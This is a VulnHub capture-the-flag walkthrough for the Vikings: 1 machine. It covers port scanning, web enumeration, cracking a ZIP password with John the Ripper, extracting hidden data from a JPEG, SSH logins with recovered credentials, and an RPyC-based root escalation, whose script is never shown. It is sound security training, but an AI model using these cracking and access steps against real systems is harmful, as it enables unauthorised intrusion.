# Vikings: 1 — CTF Walkthrough

> **Platform:** VulnHub  
> **Target:** Vikings: 1  
> **Difficulty:** Medium  
> **Key Topics:** Network Enumeration, Web Enumeration, Archive Analysis, Steganography, Credential Discovery, SSH Access, Privilege Escalation  
> **Objective:** Gain initial access to the system, pivot to another user account, and escalate privileges to `root`.

---

## Table of Contents

1. [Reconnaissance](#1-reconnaissance)
   - 1.1 Target Discovery
   - 1.2 Port Scanning and Service Enumeration
2. [Web Enumeration](#2-web-enumeration)
   - 2.1 Website Inspection
   - 2.2 Hidden File Discovery
   - 2.3 ZIP Archive Discovery
3. [Credential Discovery](#3-credential-discovery)
   - 3.1 Recovering the ZIP Archive Password
   - 3.2 Image Analysis and Hidden Data Extraction
4. [Initial Access](#4-initial-access)
5. [Pivoting to the ragnar User](#5-pivoting-to-the-ragnar-user)
   - 5.1 Local File Analysis
   - 5.2 Solving the Collatz Problem
   - 5.3 Converting Numbers to ASCII
6. [Privilege Escalation](#6-privilege-escalation)
   - 6.1 RPyC Analysis
   - 6.2 SSH Key Preparation
   - 6.3 Obtaining Root Access
7. [Retrieving the Root Flag](#7-retrieving-the-root-flag)
8. [Attack Chain Summary](#8-attack-chain-summary)
9. [Skills and Tools Demonstrated](#9-skills-and-tools-demonstrated)
10. [Conclusion](#10-conclusion)

---

## 1. Reconnaissance

### 1.1 Target Discovery

To identify active devices on the local virtual network, we use `netdiscover`:

```bash
sudo netdiscover -r 192.168.56.0/24
```

**Result:**

The target machine was discovered at the following IP address:

```text
Target IP: 192.168.56.115
```

> **Note:** The IP addresses of the attacking and target machines may vary depending on the virtual network configuration. In this scenario, the target machine uses `192.168.56.115`.

### 1.2 Port Scanning and Service Enumeration

To identify open TCP ports, determine service versions, and run standard NSE scripts, we perform a full Nmap scan:

```bash
sudo nmap -sC -sV -p- 192.168.56.115
```

![Nmap scan results](./src/nmap.png)

**Scan results:**

| Port | Service | Detected Version / Information |
|---|---|---|
| 22/tcp | SSH | OpenSSH 7.6p1 Ubuntu 4ubuntu0.5 |
| 80/tcp | HTTP | Apache httpd 2.4.29 |

Two open TCP ports were identified: SSH and HTTP. Further enumeration will focus on the web service, as it may contain information required to gain initial access.

---

## 2. Web Enumeration

### 2.1 Website Inspection

Navigate to:

```text
http://192.168.56.115
```

![Main page](./src/http.png)

The initial inspection of the main page did not reveal any obvious information that could assist with further enumeration.

Next, navigate to the `/site` directory:

```text
http://192.168.56.115/site
```

![The /site page](./src/site.png)

The page does not contain any visible content. However, inspecting its source code reveals a reference to `WebFlow-1.6`.

This should be treated as information found in the webpage's source code, rather than a confirmed version of the web server.

### 2.2 Hidden File Discovery

To discover accessible files and directories, we use `gobuster`:

```bash
gobuster dir -u http://192.168.56.115/site \
-w /usr/share/wordlists/dirb/common.txt \
-x php,txt,bak,zip,html
```

![Gobuster results](./src/gobuster.png)

**Result:**

The scan discovered a file named `war.txt`.

### 2.3 ZIP Archive Discovery

Download the discovered file using `wget`:

```bash
wget http://192.168.56.115/site/war.txt
```

Inspect its contents:

```bash
cat war.txt
```

![Contents of war.txt](./src/catwar.png)

The file contains a link to the `/war-is-over` resource.

Navigate to:

```text
http://192.168.56.115/site/war-is-over
```

![The war-is-over resource](./src/warisover.png)

The resource content resembles Base64-encoded data. We use CyberChef for initial identification.

![CyberChef analysis](./src/cyberchef.png)

**Result:**

CyberChef identifies that decoding the Base64 data may produce a ZIP archive.

Save the encoded content to a file named `encoded.txt`. Remove line breaks and spaces, then decode the data:

```bash
tr -d '\n\r ' < encoded.txt | base64 -d > output.zip
```

![Created ZIP archive](./src/zipfilecreated.png)

Inspect the archive contents:

```bash
unzip -l output.zip
```

The output is:

```text
Archive:  output.zip
  Length      Date    Time    Name
--------  ---------- -----   ----
  1429762  2021-09-03 16:00   king
--------                     -------
  1429762                     1 file
```

The archive contains a single file named `king`.

Attempt to extract it:

```bash
7z x output.zip
```

**Result:** The archive is password-protected.

![ZIP archive password prompt](./src/accessdeniedZIP.png)

The archive password must be recovered before further analysis can continue.

---

## 3. Credential Discovery

### 3.1 Recovering the ZIP Archive Password

To recover the password, we use John the Ripper with the `rockyou.txt` wordlist.

First, compile the `bleeding-jumbo` version from the official repository:

```bash
git clone https://github.com/openwall/john -b bleeding-jumbo
cd john/src
./configure && make
```

First, extract the archive hash using `zip2john`:

```bash
../run/zip2john output.zip > hash.txt
```

Then run the password-cracking process:

```bash
../run/john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

To display the recovered password:

```bash
../run/john --show hash.txt
```

![Recovered ZIP archive password](./src/zippassword.png)

**Recovered password:**

```text
ragnarok123
```

### 3.2 Image Analysis and Hidden Data Extraction

After recovering the password, extract the archive:

```bash
7z x output.zip
```

The archive contains a file named `king`. Further analysis identifies it as a JPEG image.

![The king image](./src/king.png)

Verify the file type:

```bash
file king
```

Attempt to detect hidden data using `stegseek`:

```bash
stegseek king /usr/share/wordlists/rockyou.txt
```

The attempt did not produce the expected result because a passphrase is required to extract the data.

Continue the analysis using `binwalk`:

```bash
binwalk -e king
```

![Binwalk results](./src/binwalkFailed.png)

**Result:**

An embedded ZIP archive was identified within the JPEG structure. It starts at offset `1429567` bytes (`0x15D03F`) and contains a file named `user`, which is 92 bytes in size.

Automatic extraction using `binwalk` did not complete successfully (`WARNING: One or more files failed to extract`). Therefore, manually extract the data using `dd`:

```bash
dd if=king bs=1 skip=1429567 of=hidden.zip
```

> If the file was renamed to `king.jpeg` after running `file king`, use the corresponding filename in the `dd` command. Make sure the input filename matches the actual extracted file.

Inspect the resulting archive and extract its contents:

```bash
unzip -l hidden.zip
unzip hidden.zip
```

Read the `user` file:

```bash
cat user
```

![Contents of the user file](./src/unzipUser.png)

**Result:**

The file contains the following data:

```text
//FamousBoatbuilder_floki@vikings
//f@m0usboatbuilde7
```

The recovered information contains a likely username and password that can be used to gain further access to the system.

---

## 4. Initial Access

The previous step revealed the following string:

```text
FamousBoatbuilder_floki@vikings
```

Let's examine the possible username formats:

```text
FamousBoatbuilder_floki@vikings
floki@vikings
floki
```

The username used for SSH authentication was identified as `floki`.

Connect to the target:

```bash
ssh floki@192.168.56.115
```

Enter the recovered password:

```text
f@m0usboatbuilde7
```

![Successful SSH connection](./src/sshFloki.png)

**Result:** The SSH connection is successful. An interactive shell on the target system is obtained under the `floki` account.

Initial access to the Vikings: 1 machine has been established.

---

## 5. Pivoting to the ragnar User

### 5.1 Local File Analysis

After obtaining SSH access, check the current user's identity and group memberships:

```bash
id
```

The output is:

```text
uid=1000(floki) gid=1000(floki) groups=1000(floki),4(adm),24(cdrom),30(dip),46(plugdev),108(lxd)
```

**Analysis:**

- `uid=1000` — the current account is a standard local user.
- `adm` — membership in a group that typically has access to system logs.
- `lxd` — membership in the LXD group. This is a separate area worth investigating for local privilege escalation, but group membership alone does not confirm that privilege escalation is possible.

Inspect the contents of the home directory:

```bash
ls -la
```

A file named `readme.txt` is present.

![Contents of readme.txt](./src/readme.png)

The file contains a hint related to `boat`. A file named `boat` is also present in the same directory.

Inspect its contents:

```bash
cat boat
```

![Contents of the boat file](./src/boat.png)

The file contains the following hint:

```text
#Printable chars are your ally.
#num = 29th prime-number.
collatz-conjecture(num)
```

### 5.2 Solving the Collatz Problem

The hint consists of two parts:

1. `num = 29th prime-number` — find the 29th prime number.
2. `collatz-conjecture(num)` — apply the Collatz conjecture to that number.

The 29th prime number is:

```text
109
```

The Collatz conjecture defines the following rules:

- If the number is even, divide it by 2.
- If the number is odd, multiply it by 3 and add 1.
- Repeat these operations until the sequence reaches 1.

The resulting full sequence is:

```text
109 328 164 82 41 124 62 31 94 47 142 71 214 107
322 161 484 242 121 364 182 91 274 137 412 206
103 310 155 466 233 700 350 175 526 263 790 395
1186 593 1780 890 445 1336 668 334 167 502 251
754 377 1132 566 283 850 425 1276 638 319 958
479 1438 719 2158 1079 3238 1619 4858 2429 7288
3644 1822 911 2734 1367 4102 2051 6154 3077
9232 4616 2308 1154 577 1732 866 433 1300 650
325 976 488 244 122 61 184 92 46 23 70 35 106
53 160 80 40 20 10 5 16 8 4 2 1
```

### 5.3 Converting Numbers to ASCII

The next part of the hint, `Printable chars are your ally`, indicates that printable characters should be used.

The standard ASCII range for printable characters is `32–126`, inclusive.

Select only the numbers in the Collatz sequence that fall within this range:

```text
109 82 41 124 62 94 47 71 107 121 91 103 122 61
92 46 70 35 106 53 80 40
```

Convert the decimal values into ASCII characters:

| Decimal | ASCII |
|---:|:---:|
| 109 | m |
| 82 | R |
| 41 | ) |
| 124 | \| |
| 62 | > |
| 94 | ^ |
| 47 | / |
| 71 | G |
| 107 | k |
| 121 | y |
| 91 | [ |
| 103 | g |
| 122 | z |
| 61 | = |
| 92 | \ |
| 46 | . |
| 70 | F |
| 35 | # |
| 106 | j |
| 53 | 5 |
| 80 | P |
| 40 | ( |

The resulting string is:

```text
mR)|>^/Gky[gz=\.F#j5P(
```

Test the recovered credentials for the `ragnar` user:

```bash
ssh ragnar@192.168.56.115
```

Enter the resulting string as the password:

```text
mR)|>^/Gky[gz=\.F#j5P(
```

**Result:** Successful login to the system as the `ragnar` user.

In the user's home directory, locate `user.txt`:

```bash
ls -la
cat user.txt
```

![Contents of user.txt](./src/usertxt.png)

The file contains the following value:

```text
4bf930187d0149a9e4374a4e823f867d
```

Further analysis of the home directory revealed a `.profile` file referencing the execution of a Python file named `rpyc_classic.py`.

![Contents of .profile](./src/profile.png)

This provided a reason to investigate RPyC as a possible privilege escalation vector.

---

## 6. Privilege Escalation

### 6.1 RPyC Analysis

RPyC (Remote Python Call) is a library for remotely calling Python objects and functions.

The `rpyc_classic.py` script starts an RPyC Classic Server. This mode provides the client with extensive capabilities to interact with the server's Python environment.

However, RPyC does not automatically grant `root` privileges. The client's capabilities depend on the account under which the server process runs and on the service configuration.

Therefore, the following details must be established:

- Whether the RPyC Server is running.
- Which port it is listening on.
- Which user account the server process runs under.
- Whether the service is accessible locally or over the network.

The following commands can be used to inspect running processes and listening network ports:

```bash
ps aux | grep -i rpyc
ss -lntp
```

To establish the execution context, check the effective UID of the process running RPyC.

**Technical note:** If the RPyC Server runs with `ragnar` privileges, commands executed through it will run in the `ragnar` context. A separate mechanism that grants the server process the required privileges is necessary to obtain `root` access.

### 6.2 SSH Key Preparation

Public-key authentication was used to establish SSH access from the attacking machine.

On Kali Linux, generate an SSH key pair:

```bash
ssh-keygen -t ed25519
```

Start the Apache web server:

```bash
sudo systemctl start apache2
```

Check its status:

```bash
sudo systemctl status apache2
```

Copy the public key into the web server's document root:

```bash
sudo cp ~/.ssh/id_ed25519.pub /var/www/html/
```

![Apache service status](./src/apache2status.png)

![SSH key generation and copying](./src/genandcopykey.png)

On the target machine, while logged in as `ragnar`, download the public key:

```bash
wget http://192.168.56.102/id_ed25519.pub
```

![Downloading the public key](./src/wgetpubkey.png)

### 6.3 Obtaining Root Access

While in the `/home/ragnar` directory, rename the downloaded public key:

```bash
mv id_ed25519.pub authorized_keys
```

According to the walkthrough, execute the Python script:

```bash
python3 /tmp/script.py
```

From the attacking machine, attempt to establish an SSH connection to the `root` account:

```bash
ssh root@192.168.56.115
```

![Obtaining root access](./src/iamroot.png)

**Result:** According to the provided screenshot, an interactive SSH shell with `root` privileges was obtained.

**The explanation of the mechanism requires additional details:** The command `mv id_ed25519.pub authorized_keys` creates the file in `/home/ragnar`, not in `/root/.ssh/`. Therefore, to fully explain the process, it is necessary to show how `/tmp/script.py` uses RPyC and adds the key to the `authorized_keys` file belonging to the `root` user, or otherwise provides root access.

---

## 7. Retrieving the Root Flag

Inspect the contents of the root user's home directory:

```bash
ls -la
```

Read the contents of `root.txt`:

```bash
cat root.txt
```

![Contents of root.txt](./src/root.png)

**Result:** Access to `root.txt` was obtained, confirming that the machine was successfully completed and root access was achieved.

---

## 8. Attack Chain Summary

**Key compromise path:**

1. Discover the target machine using `netdiscover`.
2. Scan open ports and identify services using Nmap.
3. Discover the `/site` web resource and enumerate hidden files using Gobuster.
4. Discover `war.txt` and follow the link to the `/war-is-over` resource.
5. Decode Base64 data and obtain a password-protected ZIP archive.
6. Recover the ZIP archive password using John the Ripper.
7. Analyze the JPEG file, identify an embedded ZIP archive, and extract the `user` file.
8. Recover credentials and obtain SSH access as the `floki` user.
9. Analyze local files, solve the Collatz problem, and convert the result into printable ASCII characters.
10. Obtain SSH access as the `ragnar` user.
11. Investigate RPyC and prepare an SSH key.
12. Obtain root access and read `root.txt`.

---

## 9. Skills and Tools Demonstrated

### 9.1 Skills Demonstrated

- Network Reconnaissance and Port Scanning.
- Web Enumeration and Directory Discovery.
- Base64-encoded Data Analysis.
- Working with Password-Protected ZIP Archives.
- Dictionary-Based Password Cracking.
- JPEG File Structure Analysis.
- Detection and Manual Extraction of Embedded Archives.
- Credential Discovery.
- SSH Authentication.
- Linux Local File Analysis.
- Working with Mathematical Hints and ASCII Encoding.
- Python/RPyC Service Analysis.
- SSH Public Key Authentication.
- Linux Privilege Escalation.

### 9.2 Tools Used

| Tool | Purpose |
|---|---|
| `netdiscover` | Discovering active devices on the local network |
| `nmap` | Port scanning and service version detection |
| `gobuster` | Discovering hidden web directories and files |
| `wget` | Downloading files |
| CyberChef | Analyzing and decoding Base64 data |
| `base64` | Base64 decoding |
| `7z` / `unzip` | Working with ZIP archives |
| John the Ripper | Recovering the ZIP archive password |
| `zip2john` | Extracting the ZIP archive hash for John the Ripper |
| `stegseek` | Checking JPEG files for hidden data |
| `binwalk` | Analyzing file structures and detecting embedded data |
| `dd` | Manually extracting data from a specified offset |
| SSH | Remote system access |
| Apache2 | Serving the public SSH key |
| RPyC | Investigating remote Python call functionality |

---

## 10. Conclusion

During the Vikings: 1 challenge, a step-by-step Linux system compromise process was demonstrated. It involved network reconnaissance, web enumeration, encoded data analysis, archive password recovery, and the extraction of hidden information from an image.

The recovered credentials enabled an SSH connection to the system as the `floki` user. Further analysis of local files revealed a mathematical hint that led to the recovery of the `ragnar` user's password.

In the next stage, RPyC was investigated and SSH public-key authentication was used. According to the walkthrough results, this ultimately allowed root access to be obtained.

### Key Security Takeaways

- Hidden web resources and files may expose information that can help an attacker gain initial access.
- Password protection does not guarantee archive security when weak or predictable passwords are used.
- Embedded data in files may remain undetected during ordinary file inspection.
- Credential reuse or improper credential storage can facilitate lateral movement between user accounts.
- Remote code execution services, including RPyC, should have restricted network access and run with the least privileges necessary.
- SSH keys and `authorized_keys` files must be stored with appropriate permissions and controlled by the relevant administrator.

---

**Platform:** VulnHub  
**Machine:** Vikings: 1  
**Status:** Completed  
**Result:** Root Access Obtained